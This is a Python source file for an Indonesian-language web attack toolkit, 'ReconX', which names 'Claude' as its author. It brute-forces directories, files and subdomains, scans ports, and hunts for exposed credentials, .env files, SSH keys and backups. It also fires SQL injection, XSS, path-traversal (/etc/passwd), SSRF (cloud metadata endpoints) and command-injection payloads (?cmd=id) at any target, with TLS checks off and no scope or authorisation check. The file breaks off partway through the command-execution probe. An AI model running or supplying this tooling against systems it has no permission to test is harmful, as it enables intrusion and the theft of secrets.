# ─────────────────────────────────────────────────────────────────
#  tools.py — Menu Utama ReconX (Butuh Login Dulu)
#  Isi: Bug Hunter | Style | Download
# ─────────────────────────────────────────────────────────────────

import sys

# ── Proteksi: tolak jika dijalankan langsung tanpa login ──
if __name__ == '__main__':
    # Cek warna untuk pesan error (definisikan lokal dulu)
    RED  = "\033[91m"
    BOLD = "\033[1m"
    RST  = "\033[0m"
    print(f"\n  {RED}{BOLD}{'─'*35}{RST}")
    print(f"  {RED}{BOLD}  ⛔  AKSES DITOLAK  ⛔{RST}")
    print(f"  {RED}  Jalankan login.py terlebih dahulu!{RST}")
    print(f"  {RED}{BOLD}{'─'*35}{RST}\n")
    sys.exit()

"""
ReconX v3.0 - Interactive Menu Suite
Author  : Claude
Kategori: Bug Hunter | Style | Download
"""

import sys, time, threading, queue, os, socket, json, re, subprocess
from datetime import datetime
from urllib.parse import urlparse

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[!] requests not found. Install: pip install requests")
    sys.exit(1)

# ─────────────────────────── ANSI COLORS ───────────────────────────
class C:
    RESET   = "\033[0m"
    BOLD    = "\033[1m"
    CYAN    = "\033[96m"
    GREEN   = "\033[92m"
    YELLOW  = "\033[93m"
    ORANGE  = "\033[38;5;214m"
    RED     = "\033[91m"
    PURPLE  = "\033[95m"
    BLUE    = "\033[94m"
    DIM     = "\033[2m"
    WHITE   = "\033[97m"
    TEAL    = "\033[38;5;87m"
    PINK    = "\033[38;5;205m"

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

# ═══════════════════════════════════════════════════════════════════
#  WORDLISTS (dari rc.py original)
# ═══════════════════════════════════════════════════════════════════
DEFAULT_DIRS = [
    "admin","login","dashboard","api","v1","v2","v3","static","assets",
    "uploads","images","img","css","js","backup","bak","old","temp","tmp",
    "test","dev","staging","config","conf","settings","setup","install",
    "includes","inc","lib","src","app","public","private","hidden",
    "secret","user","users","account","accounts","panel","cp","cPanel",
    "phpmyadmin","db","database","sql","logs","log","error","errors",
    "debug","cache","media","files","data","download","downloads","wp-admin",
    "wp-content","wp-includes",".git",".env","server-status","robots.txt",
    "sitemap.xml","crossdomain.xml","xmlrpc.php","readme","README",
    "CHANGELOG","LICENSE","info","phpinfo.php","console","shell","cmd",
    "cgi-bin","bin","etc","proc","sys","var","home","root","opt",
    "admin2","superadmin","management","manager","manage","system",
    "portal","intranet","extranet","internal","corp","corporate",
    "employee","staff","hr","finance","accounting","crm","erp",
    "report","reports","analytics","metrics","stats","statistics",
    "archive","archives","history","audit","auditlog",
    "swagger","api-docs","redoc","openapi","graphql","rest",
]
DEFAULT_SUBS = [
    "www","mail","ftp","smtp","pop","ns1","ns2","dns","vpn","remote",
    "api","dev","staging","test","beta","demo","admin","portal","m",
    "mobile","app","cdn","static","media","images","img","assets",
    "blog","shop","store","forum","support","help","docs","wiki",
    "login","auth","sso","secure","ssl","webmail","autodiscover",
    "monitor","status","dashboard","panel","cp","whm","cpanel",
    "server","cloud","git","svn","jira","gitlab","jenkins","ci",
    "mx","imap","exchange","smtp2","smtp3","relay","mx1","mx2",
    "intranet","internal","extranet","vpn2","remote2","owa","outlook",
    "dev2","staging2","uat","qa","pre-prod","preprod","prod",
    "db","database","mysql","postgres","redis","mongo","elastic",
    "k8s","kube","kubernetes","docker","registry","harbor",
    "backup","bak","old","new","next","preview","sandbox",
    "payment","pay","billing","invoice","checkout","cart",
    "video","stream","media2","files","upload","download",
    "proxy","gateway","lb","loadbalancer","edge","forward",
    "search","solr","elastic","kibana","grafana","prometheus",
]
DEFAULT_FILES = [
    "index.php","index.html","index.asp","index.aspx","default.php",
    "login.php","admin.php","config.php","wp-config.php","configuration.php",
    "settings.php","database.php","db.php","connect.php","connection.php",
    "setup.php","install.php","upgrade.php","update.php","backup.php",
    ".htaccess",".htpasswd",".env",".env.local",".env.backup",
    "web.config","applicationContext.xml","struts.xml","beans.xml",
    "robots.txt","sitemap.xml","crossdomain.xml","clientaccesspolicy.xml",
    "phpinfo.php","info.php","test.php","debug.php","shell.php",
    "readme.txt","README.md","CHANGELOG.md","LICENSE","TODO.txt",
    "error_log","access_log","server.log","debug.log","application.log",
    "dump.sql","backup.sql","db.sql","database.sql","backup.zip",
    "backup.tar.gz","www.zip","site.zip","html.zip",
    "id_rsa","id_rsa.pub","authorized_keys","known_hosts",
    "package.json","composer.json","Gemfile","requirements.txt",
    "Makefile","Dockerfile","docker-compose.yml",
    ".DS_Store",".bash_history",".bashrc",".profile",
    "WEB-INF/web.xml","META-INF/MANIFEST.MF",
    "wp-login.php","xmlrpc.php","wp-cron.php",
    "config.yml","config.yaml","config.json","config.ini","config.toml",
    ".git/HEAD",".git/config",".svn/entries",".hg/hgrc",
]
DEFAULT_API = [
    "api/v1/users","api/v1/user","api/v1/admin","api/v1/login","api/v1/auth",
    "api/v1/register","api/v1/token","api/v1/config","api/v1/settings",
    "api/v1/health","api/v1/status","api/v1/ping","api/v1/version",
    "api/v1/docs","api/v1/swagger","api/v1/openapi","api/v1/schema",
    "api/v2/users","api/v2/admin","api/v2/login","api/v2/token",
    "api/users","api/admin","api/login","api/logout","api/me","api/profile",
    "api/token","api/refresh","api/forgot-password","api/reset-password",
    "api/upload","api/export","api/import","api/download","api/bulk",
    "api/search","api/filter","api/list","api/create","api/delete",
    "graphql","graphql/console","graphiql","graphql-explorer",
    "swagger","swagger-ui","swagger.json","swagger.yaml","api-docs",
    "openapi.json","openapi.yaml","redoc","docs/api",
    "oauth/authorize","oauth/token","oauth/callback",
    ".well-known/openid-configuration",".well-known/jwks.json",
]
DEFAULT_BACKUP = [
    "backup.zip","backup.tar.gz","backup.tar","backup.tgz","backup.rar",
    "backup.7z","backup.bz2","site.zip","site.tar.gz","www.zip",
    "html.zip","web.zip","public.zip","htdocs.zip","httpdocs.zip",
    "web_backup.zip","full_backup.zip","db_backup.zip","database.zip",
    "backup_2024.zip","backup_2023.zip","backup_old.zip","backup_new.zip",
    "dump.sql","backup.sql","db.sql","database.sql","mysql.sql",
    "data.sql","export.sql","full.sql","schema.sql",
    "config.php.bak","config.bak","wp-config.php.bak",".env.bak",".env.old",
    "error.log","error_log","access.log","access_log","debug.log",
    "app.log","application.log","laravel.log","storage/logs/laravel.log",
]
DEFAULT_VULN = [
    "?file=../../../etc/passwd","?page=../../../etc/passwd",
    "?include=../../../etc/passwd","?path=../../../etc/passwd",
    "?redirect=http://evil.com","?url=http://evil.com",
    "?next=http://evil.com","?return=http://evil.com",
    "?id=1'","?id=1 OR 1=1","?id=1 AND 1=1",
    "?user=admin'--","?search=test'",
    "?url=http://169.254.169.254/","?host=169.254.169.254",
    "?server=169.254.169.254","?endpoint=http://localhost",
    "?cmd=id","?exec=id","?command=id","?run=id",
    "actuator","actuator/env","actuator/health","actuator/info",
    "actuator/heapdump","actuator/trace","actuator/metrics",
    "console","laravel-horizon","telescope","_debugbar",
    "adminer","adminer.php","phpmyadmin","myadmin","pma",
    "wp-login.php","admin/login","administrator","admin/index.php",
    "api/users/1","api/users/0","api/user/1","api/account/1",
    "cgi-bin/bash","vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
]
DEFAULT_PARAMS = [
    "?debug=true","?debug=1","?test=1","?dev=1","?mode=debug",
    "?verbose=true","?trace=true","?show_errors=1","?display_errors=1",
    "?admin=true","?admin=1","?is_admin=1","?role=admin","?privilege=admin",
    "?user=admin","?username=admin","?id=1","?uid=1","?user_id=1",
    "?token=test","?key=test","?api_key=test","?secret=test",
    "?callback=test","?jsonp=test","?format=json","?format=xml",
    "?cmd=id","?source=1","?show=source","?php=1","?raw=1",
    "?_debug=1","?XDEBUG_SESSION_START=1","?wsdl","?wadl",
    "?file=index.php","?include=header.php","?view=index",
    "?redirect=test","?next=test","?return=test","?goto=test",
]
COMMON_PORTS = [
    (21,"FTP"),(22,"SSH"),(23,"Telnet"),(25,"SMTP"),(53,"DNS"),
    (80,"HTTP"),(110,"POP3"),(143,"IMAP"),(443,"HTTPS"),(445,"SMB"),
    (1433,"MSSQL"),(1521,"Oracle"),(2375,"Docker"),(3000,"Dev/Grafana"),
    (3306,"MySQL"),(3389,"RDP"),(5000,"Flask/Dev"),(5432,"PostgreSQL"),
    (5601,"Kibana"),(5900,"VNC"),(6379,"Redis"),(7001,"WebLogic"),
    (8000,"HTTP-Alt"),(8080,"HTTP-Proxy"),(8443,"HTTPS-Alt"),
    (8888,"Jupyter"),(9000,"PHP-FPM"),(9200,"Elasticsearch"),
    (27017,"MongoDB"),(50000,"Jenkins"),
]
TECH_SIGNATURES = {
    "WordPress":    [("body","wp-content"),("body","wp-includes")],
    "Drupal":       [("header","x-generator","drupal"),("body","drupal.js")],
    "Joomla":       [("body","joomla"),("body","/components/com_")],
    "Laravel":      [("header","set-cookie","laravel_session")],
    "Django":       [("header","set-cookie","csrftoken"),("body","django")],
    "ASP.NET":      [("header","x-powered-by","asp.net")],
    "Spring Boot":  [("body","whitelabel error page")],
    "Express.js":   [("header","x-powered-by","express")],
    "Next.js":      [("header","x-powered-by","next.js"),("body","__next")],
    "React":        [("body","react-root"),("body","__REACT")],
    "Vue.js":       [("body","__vue__"),("body","vue-app")],
    "Angular":      [("body","ng-version="),("body","ng-app")],
    "Apache":       [("header","server","apache")],
    "Nginx":        [("header","server","nginx")],
    "IIS":          [("header","server","iis")],
    "PHP":          [("header","x-powered-by","php")],
    "Cloudflare":   [("header","cf-ray",""),("header","server","cloudflare")],
    "MySQL":        [("body","you have an error in your sql syntax")],
    "phpMyAdmin":   [("body","phpmyadmin"),("body","pma_")],
    "Jenkins":      [("body","dashboard [jenkins]"),("header","x-jenkins","")],
}
SECURITY_HEADERS = [
    ("Strict-Transport-Security","HSTS"),
    ("Content-Security-Policy","CSP"),
    ("X-Frame-Options","Clickjacking Protection"),
    ("X-Content-Type-Options","MIME Sniffing Protection"),
    ("X-XSS-Protection","XSS Protection"),
    ("Referrer-Policy","Referrer Policy"),
    ("Permissions-Policy","Permissions Policy"),
    ("Access-Control-Allow-Origin","CORS"),
    ("X-Powered-By","Tech Disclosure (bad)"),
    ("Server","Server Disclosure (bad)"),
]

# ═══════════════════════════════════════════════════════════════════
#  SPINNER & SHARED STATE
# ═══════════════════════════════════════════════════════════════════
class Spinner:
    def __init__(self):
        self.frames = ["⠋","⠙","⠹","⠸","⠼","⠴","⠦","⠧","⠇","⠏"]
        self.i = 0
        self._lock = threading.Lock()
    def next(self):
        with self._lock:
            f = self.frames[self.i % len(self.frames)]
            self.i += 1
            return f

spinner      = Spinner()
results      = []
results_lock = threading.Lock()
print_lock   = threading.Lock()
scanned_count = 0
scanned_lock  = threading.Lock()

SESSION = requests.Session()
SESSION.headers.update({
    "User-Agent": "Mozilla/5.0 (ReconX/3.0) Python-Requests",
    "Accept": "text/html,application/xhtml+xml,application/json,*/*",
})

# ═══════════════════════════════════════════════════════════════════
#  STATUS HELPERS
# ═══════════════════════════════════════════════════════════════════
def status_color(code):
    if code is None:         return C.DIM,    "TIMEOUT/ERR"
    if 200 <= code < 300:    return C.GREEN,  "OK"
    if 300 <= code < 400:    return C.YELLOW, "REDIRECT"
    if code == 401:          return C.ORANGE, "UNAUTHORIZED"
    if code == 403:          return C.ORANGE, "FORBIDDEN"
    if code == 404:          return C.RED,    "NOT FOUND"
    if code == 429:          return C.PURPLE, "RATE LIMITED"
    if 500 <= code < 600:    return C.RED,    "SERVER ERROR"
    return C.DIM, "UNKNOWN"

def status_icon(code):
    if code is None:         return "✗"
    if 200 <= code < 300:    return "✓"
    if 300 <= code < 400:    return "↳"
    if code == 403:          return "⊘"
    if code == 404:          return "✗"
    if 500 <= code < 600:    return "!"
    return "?"

# ═══════════════════════════════════════════════════════════════════
#  HTTP PROBE
# ═══════════════════════════════════════════════════════════════════
def probe(url, timeout=5, follow=True):
    try:
        r = SESSION.request("GET", url, timeout=timeout, verify=False, allow_redirects=follow)
        return r.status_code, len(r.content), r.url, dict(r.headers), r.text[:5000]
    except Exception:
        return None, 0, url, {}, ""

# ═══════════════════════════════════════════════════════════════════
#  WORKER
# ═══════════════════════════════════════════════════════════════════
def worker(task_queue, timeout, follow, total, show_filter="found"):
    global scanned_count
    while True:
        try:
            url, label = task_queue.get_nowait()
        except queue.Empty:
            break

        code, size, final_url, headers, body = probe(url, timeout=timeout, follow=follow)

        with scanned_lock:
            scanned_count += 1
            cur = scanned_count

        color, status_text = status_color(code)
        icon = status_icon(code)

        show = False
        if show_filter == "all":                              show = True
        elif show_filter == "found" and code not in (None, 404): show = True
        elif show_filter == "ok" and code and 200 <= code < 300: show = True

        if show:
            size_str = f"{size}B" if size < 1024 else f"{size//1024}KB"
            redir = f" {C.DIM}→ {final_url}{C.RESET}" if final_url != url else ""
            tag = f"{C.TEAL}[{label.upper()}]{C.RESET}"
            line = (f"  {color}{icon}{C.RESET} {tag} "
                    f"{C.WHITE}{url:<50}{C.RESET} "
                    f"{color}[{code if code else 'ERR'}]{C.RESET} "
                    f"{C.DIM}{status_text:<15}{C.RESET} "
                    f"{C.CYAN}{size_str:>8}{C.RESET}{redir}")
            with print_lock:
                sys.stdout.write("\r\033[K")
                print(line)
            with results_lock:
                results.append({"url":url,"code":code,"status":status_text,
                                 "size":size,"final_url":final_url,"label":label})

        pct = int((cur / total) * 40)
        bar = f"{'█'*pct}{'░'*(40-pct)}"
        with print_lock:
            sys.stdout.write(f"\r  {C.CYAN}{spinner.next()}{C.RESET} [{C.CYAN}{bar}{C.RESET}] "
                             f"{C.BOLD}{cur}/{total}{C.RESET} {C.DIM}Scanning...{C.RESET}")
            sys.stdout.flush()
        task_queue.task_done()

# ═══════════════════════════════════════════════════════════════════
#  TASK BUILDERS
# ═══════════════════════════════════════════════════════════════════
def build_tasks_dir(t, wl):    return [(f"{t.rstrip('/')}/{w}","dir") for w in wl]
def build_tasks_file(t, wl):   return [(f"{t.rstrip('/')}/{w}","file") for w in wl]
def build_tasks_api(t, wl):    return [(f"{t.rstrip('/')}/{w}","api") for w in wl]
def build_tasks_backup(t, wl): return [(f"{t.rstrip('/')}/{w}","backup") for w in wl]
def build_tasks_vuln(t, wl):   return [(f"{t.rstrip('/')}/{w}","vuln") for w in wl]
def build_tasks_params(t, wl): return [(f"{t.rstrip('/')}{w}","params") for w in wl]
def build_tasks_sub(t, wl):
    if "://" in t:
        proto, rest = t.split("://", 1)
    else:
        proto, rest = "http", t
    return [(f"{proto}://{s}.{rest.rstrip('/')}","sub") for s in wl]

# ═══════════════════════════════════════════════════════════════════
#  RUN HEADERS
# ═══════════════════════════════════════════════════════════════════
def run_headers(target, timeout=5):
    print(f"\n  {C.BOLD}{C.CYAN}[HEADERS] Security Header Analysis → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final_url, headers, body = probe(target, timeout=timeout)
    if code is None:
        print(f"  {C.RED}[✗] Tidak bisa konek ke {target}{C.RESET}"); return
    print(f"  {C.DIM}Response: {code} | Size: {size}B | Final: {final_url}{C.RESET}\n")
    good, bad = [], []
    for header, label in SECURITY_HEADERS:
        val = next((v for k,v in headers.items() if k.lower()==header.lower()), None)
        if header in ("X-Powered-By","Server"):
            if val: bad.append(f"  {C.YELLOW}[~]{C.RESET} {C.BOLD}{label:<30}{C.RESET} {C.YELLOW}{header}: {val}{C.RESET}")
            else:   good.append(f"  {C.GREEN}[✓]{C.RESET} {C.BOLD}{label:<30}{C.RESET} {C.DIM}Not disclosed{C.RESET}")
        else:
            if val: good.append(f"  {C.GREEN}[✓]{C.RESET} {C.BOLD}{label:<30}{C.RESET} {C.DIM}{val[:60]}{C.RESET}")
            else:   bad.append(f"  {C.RED}[✗]{C.RESET} {C.BOLD}{label:<30}{C.RESET} {C.RED}MISSING{C.RESET}")
            with results_lock:
                if not val:
                    results.append({"url":target,"code":code,"status":f"MISSING-HEADER: {header}",
                                    "size":size,"final_url":final_url,"label":"headers"})
    print(f"  {C.GREEN}Present:{C.RESET}")
    for g in good: print(g)
    print(f"\n  {C.RED}Issues:{C.RESET}")
    for b in bad: print(b)
    print(f"\n  {C.CYAN}All Headers:{C.RESET}")
    for k,v in headers.items():
        print(f"  {C.DIM}  {k}: {v[:80]}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  RUN TECH
# ═══════════════════════════════════════════════════════════════════
def run_tech(target, timeout=5):
    print(f"\n  {C.BOLD}{C.CYAN}[TECH] Technology Fingerprinting → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    detected = {}
    for url in [target, target.rstrip("/")+"/robots.txt"]:
        code, size, final_url, headers, body = probe(url, timeout=timeout)
        if code is None: continue
        body_lower = body.lower()
        hdrs_lower = {k.lower():v.lower() for k,v in headers.items()}
        for tech, sigs in TECH_SIGNATURES.items():
            if tech in detected: continue
            for sig in sigs:
                sig_type, key = sig[0], sig[1]
                val = sig[2] if len(sig)>2 else ""
                if sig_type == "header":
                    hval = hdrs_lower.get(key,"")
                    if (val=="" and hval) or (val and val in hval):
                        detected[tech] = hval; break
                elif sig_type == "body":
                    if key.lower() in body_lower:
                        detected[tech] = "body"; break
    if detected:
        print(f"  {C.GREEN}Teknologi terdeteksi:{C.RESET}")
        for t,v in detected.items():
            print(f"  {C.GREEN}  ✓{C.RESET} {C.BOLD}{t:<22}{C.RESET} {C.DIM}{v}{C.RESET}")
            with results_lock:
                results.append({"url":target,"code":0,"status":f"TECH: {t}","size":0,"final_url":target,"label":"tech"})
    else:
        print(f"  {C.DIM}Tidak ada teknologi terdeteksi.{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  RUN PORTS
# ═══════════════════════════════════════════════════════════════════
def run_ports(target, timeout=3, threads_count=30):
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname
    print(f"\n  {C.BOLD}{C.CYAN}[PORTS] Port Scanner → {host}{C.RESET}")
    print(f"  {C.DIM}Scanning {len(COMMON_PORTS)} ports...{C.RESET}")
    print(f"  {C.DIM}{'─'*50}{C.RESET}")
    open_ports = []
    plock = threading.Lock()
    pqueue = queue.Queue()
    for port,svc in COMMON_PORTS: pqueue.put((port,svc))
    total = len(COMMON_PORTS)
    done = [0]

    def scan_port_worker():
        while True:
            try: port, svc = pqueue.get_nowait()
            except queue.Empty: break
            try:
                s = socket.socket(); s.settimeout(min(timeout,2))
                is_open = s.connect_ex((host,port))==0; s.close()
            except: is_open = False
            with plock:
                done[0] += 1
                pct = int((done[0]/total)*30)
                bar = f"{'█'*pct}{'░'*(30-pct)}"
                if is_open:
                    open_ports.append((port,svc))
                    sys.stdout.write("\r\033[K")
                    print(f"  {C.GREEN}[✓]{C.RESET} {C.BOLD}{port:<6}{C.RESET} {C.GREEN}OPEN{C.RESET}  {C.YELLOW}{svc}{C.RESET}")
                sys.stdout.write(f"\r  {C.CYAN}{spinner.next()}{C.RESET} [{C.CYAN}{bar}{C.RESET}] {done[0]}/{total}")
                sys.stdout.flush()
            pqueue.task_done()

    ths = [threading.Thread(target=scan_port_worker,daemon=True) for _ in range(min(threads_count,total))]
    for t in ths: t.start()
    for t in ths: t.join()
    sys.stdout.write("\r\033[K")
    if open_ports:
        print(f"\n  {C.GREEN}{C.BOLD}Port Terbuka:{C.RESET}")
        for port,svc in sorted(open_ports):
            print(f"  {C.GREEN}  ✓{C.RESET} {C.BOLD}{port:<6}{C.RESET} {C.YELLOW}{svc}{C.RESET}")
            with results_lock:
                results.append({"url":f"{host}:{port}","code":0,"status":f"OPEN: {svc}","size":0,"final_url":f"{host}:{port}","label":"ports"})
    else:
        print(f"\n  {C.DIM}Tidak ada port terbuka ditemukan.{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  RUN HTTP SCAN
# ═══════════════════════════════════════════════════════════════════
def run_http_scan(target, modes_list, threads_n=20, timeout=5, show="found"):
    global scanned_count, results
    scanned_count = 0
    results = []

    all_tasks = []
    for mode in modes_list:
        if mode == "dir":     all_tasks += build_tasks_dir(target, DEFAULT_DIRS)
        elif mode == "file":  all_tasks += build_tasks_file(target, DEFAULT_FILES)
        elif mode == "sub":   all_tasks += build_tasks_sub(target, DEFAULT_SUBS)
        elif mode == "api":   all_tasks += build_tasks_api(target, DEFAULT_API)
        elif mode == "backup":all_tasks += build_tasks_backup(target, DEFAULT_BACKUP)
        elif mode == "vuln":  all_tasks += build_tasks_vuln(target, DEFAULT_VULN)
        elif mode == "params":all_tasks += build_tasks_params(target, DEFAULT_PARAMS)
        elif mode == "headers": run_headers(target, timeout)
        elif mode == "tech":  run_tech(target, timeout)
        elif mode == "ports": run_ports(target, timeout, threads_n)

    http_tasks = [(url,lbl) for url,lbl in all_tasks]
    if not http_tasks: return

    total = len(http_tasks)
    print(f"\n  {C.BOLD}Total Tasks:{C.RESET} {C.CYAN}{total}{C.RESET}")
    print(f"\n  {C.DIM}{'─'*90}{C.RESET}")
    print(f"  {C.DIM}{'TAG':<12}{'URL':<52}{'CODE':<7}{'STATUS':<16}{'SIZE':>8}{C.RESET}")
    print(f"  {C.DIM}{'─'*90}{C.RESET}\n")

    q = queue.Queue()
    for task in http_tasks: q.put(task)
    ths = [threading.Thread(target=worker,args=(q,timeout,True,total,show),daemon=True)
           for _ in range(min(threads_n,total or 1))]
    for t in ths: t.start()
    try:
        for t in ths: t.join()
    except KeyboardInterrupt:
        print(f"\n\n  {C.YELLOW}[!] Dibatalkan oleh user{C.RESET}")
    sys.stdout.write("\r\033[K")

def print_summary_results(elapsed):
    print(f"\n\n{C.BOLD}{C.CYAN}  {'═'*65}{C.RESET}")
    print(f"  {C.BOLD}  HASIL SCAN{C.RESET}")
    print(f"  {C.CYAN}{'═'*65}{C.RESET}")
    by_label = {}
    for r in results: by_label.setdefault(r['label'],[]).append(r)
    for lbl,items in by_label.items():
        print(f"\n  {C.YELLOW}[{lbl.upper()}] — {len(items)} ditemukan{C.RESET}")
        by_code = {}
        for r in items:
            if lbl in ("headers","tech","ports"):
                print(f"      {C.DIM}» {r['status']}{C.RESET}")
                break
            by_code.setdefault(r['code'],[]).append(r['url'])
        for code, urls in by_code.items():
            col, lbl_txt = status_color(code)
            print(f"    {col}[{code if code else 'ERR'}] {lbl_txt:<18}{C.RESET} {C.BOLD}{len(urls)} found{C.RESET}")
            for url in urls[:5]: print(f"        {C.DIM}{url}{C.RESET}")
            if len(urls)>5: print(f"        {C.DIM}... dan {len(urls)-5} lainnya{C.RESET}")
    print(f"\n  {C.CYAN}{'═'*65}{C.RESET}")
    print(f"  {C.BOLD}  Total Ditemukan : {C.GREEN}{len(results)}{C.RESET}")
    print(f"  {C.BOLD}  Waktu           : {C.CYAN}{elapsed:.2f}s{C.RESET}")
    print(f"  {C.CYAN}{'═'*65}{C.RESET}\n")


# ═══════════════════════════════════════════════════════════════════
#  TOOLS TAMBAHAN — SQL INJECTION PROBE
# ═══════════════════════════════════════════════════════════════════
SQLI_PAYLOADS = [
    "?id=1'", "?id=1\"", "?id=1 OR 1=1", "?id=1 AND 1=1",
    "?id=1 OR '1'='1", "?id=1'--", "?id=1' OR '1'='1'--",
    "?id=1 UNION SELECT NULL--", "?id=1 UNION SELECT NULL,NULL--",
    "?id=1 AND SLEEP(3)--", "?search=test'", "?user=admin'--",
    "?q=1' ORDER BY 1--", "?q=1' ORDER BY 2--",
]
SQLI_ERRORS = [
    "you have an error in your sql syntax","warning: mysql",
    "unclosed quotation mark","quoted string not properly terminated",
    "microsoft ole db provider for sql","odbc sql server driver",
    "ora-01756","pg_query","sqlite3.operationalerror",
    "sqlstate","syntax error","mysql_fetch",
]

def run_sqli(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[SQLi] SQL Injection Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for payload in SQLI_PAYLOADS:
        url = target.rstrip("/") + payload
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        body_low = body.lower()
        triggered = [e for e in SQLI_ERRORS if e in body_low]
        if triggered:
            print(f"  {C.RED}[!]{C.RESET} {C.BOLD}POSSIBLE SQLi{C.RESET} → {C.CYAN}{url}{C.RESET}")
            print(f"       {C.DIM}Trigger: {triggered[0]}{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"SQLI-TRIGGER","size":size,"final_url":final,"label":"sqli"})
        else:
            print(f"  {C.DIM}[-] {url[:70]}{C.RESET}")
    if not found:
        print(f"\n  {C.DIM}Tidak ada indikasi SQLi ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} titik potensi SQLi ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  XSS PROBE
# ═══════════════════════════════════════════════════════════════════
XSS_PAYLOADS = [
    "<script>alert(1)</script>","<img src=x onerror=alert(1)>",
    "'\"><script>alert(1)</script>","<svg/onload=alert(1)>",
    "javascript:alert(1)","<body onload=alert(1)>",
    "\"><img src=x onerror=alert(1)>","<ScRiPt>alert(1)</ScRiPt>",
]
XSS_PARAMS = ["?q=","?search=","?s=","?query=","?keyword=","?name=","?input=","?text="]

def run_xss(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[XSS] Cross-Site Scripting Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in XSS_PARAMS:
        for payload in XSS_PAYLOADS[:5]:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if payload.lower() in body.lower() or payload[:10].lower() in body.lower():
                print(f"  {C.ORANGE}[!]{C.RESET} {C.BOLD}REFLECTED{C.RESET} → {C.CYAN}{url[:70]}{C.RESET}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"XSS-REFLECTED","size":size,"final_url":final,"label":"xss"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada refleksi XSS ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.ORANGE}[!] {len(found)} potensi XSS ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  LFI PROBE
# ═══════════════════════════════════════════════════════════════════
LFI_PAYLOADS = [
    "../../../etc/passwd","..%2F..%2F..%2Fetc%2Fpasswd",
    "....//....//....//etc/passwd","/etc/passwd","/etc/hosts",
    "C:\\Windows\\system32\\drivers\\etc\\hosts",
    "../../../../windows/win.ini","../../../proc/self/environ",
]
LFI_PARAMS = ["?file=","?page=","?include=","?path=","?doc=","?lang=","?template=","?view="]
LFI_INDICATORS = ["root:x:","[boot loader]","localhost","127.0.0.1","DOCUMENT_ROOT"]

def run_lfi(target, timeout=5):
    print(f"\n  {C.PURPLE}{C.BOLD}[LFI] Local File Inclusion Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in LFI_PARAMS:
        for payload in LFI_PAYLOADS:
            url = target.rstrip("/") + param + payload
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            hits = [i for i in LFI_INDICATORS if i in body]
            if hits:
                print(f"  {C.PURPLE}[!]{C.RESET} {C.BOLD}LFI TRIGGERED{C.RESET} → {C.CYAN}{url[:70]}{C.RESET}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"LFI-TRIGGER","size":size,"final_url":final,"label":"lfi"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi LFI ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.PURPLE}[!] {len(found)} potensi LFI ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  SSRF PROBE
# ═══════════════════════════════════════════════════════════════════
SSRF_PAYLOADS = [
    "http://169.254.169.254/latest/meta-data/","http://169.254.169.254/latest/user-data/",
    "http://metadata.google.internal/","http://localhost/","http://127.0.0.1/",
    "http://[::1]/","file:///etc/passwd","dict://127.0.0.1:11211/",
]
SSRF_PARAMS = ["?url=","?host=","?server=","?endpoint=","?redirect=","?uri=","?proxy=","?target=","?fetch=","?link="]
SSRF_INDICATORS = ["ami-id","instance-id","metadata","computeMetadata","root:x:"]

def run_ssrf(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[SSRF] Server-Side Request Forgery Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in SSRF_PARAMS:
        for payload in SSRF_PAYLOADS[:5]:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            hits = [i for i in SSRF_INDICATORS if i.lower() in body.lower()]
            if hits:
                print(f"  {C.TEAL}[!]{C.RESET} {C.BOLD}SSRF INDICATOR{C.RESET} → {C.CYAN}{url[:70]}{C.RESET}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"SSRF-INDICATOR","size":size,"final_url":final,"label":"ssrf"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi SSRF ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.TEAL}[!] {len(found)} potensi SSRF ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  RCE PROBE
# ═══════════════════════════════════════════════════════════════════
RCE_PAYLOADS = [
    "?cmd=id","?exec=id","?command=id","?run=id","?shell=id",
    "?cmd=whoami","?cmd=ls","?cmd=echo+RCETESTPWN","?exec=echo+RCETESTPWN",
]
RCE_INDICATORS = ["uid=","root","www-data","daemon","RCETESTPWN","volume serial"]

def run_rce(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[RCE] Remote Code Execution Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for payload in RCE_PAYLOADS:
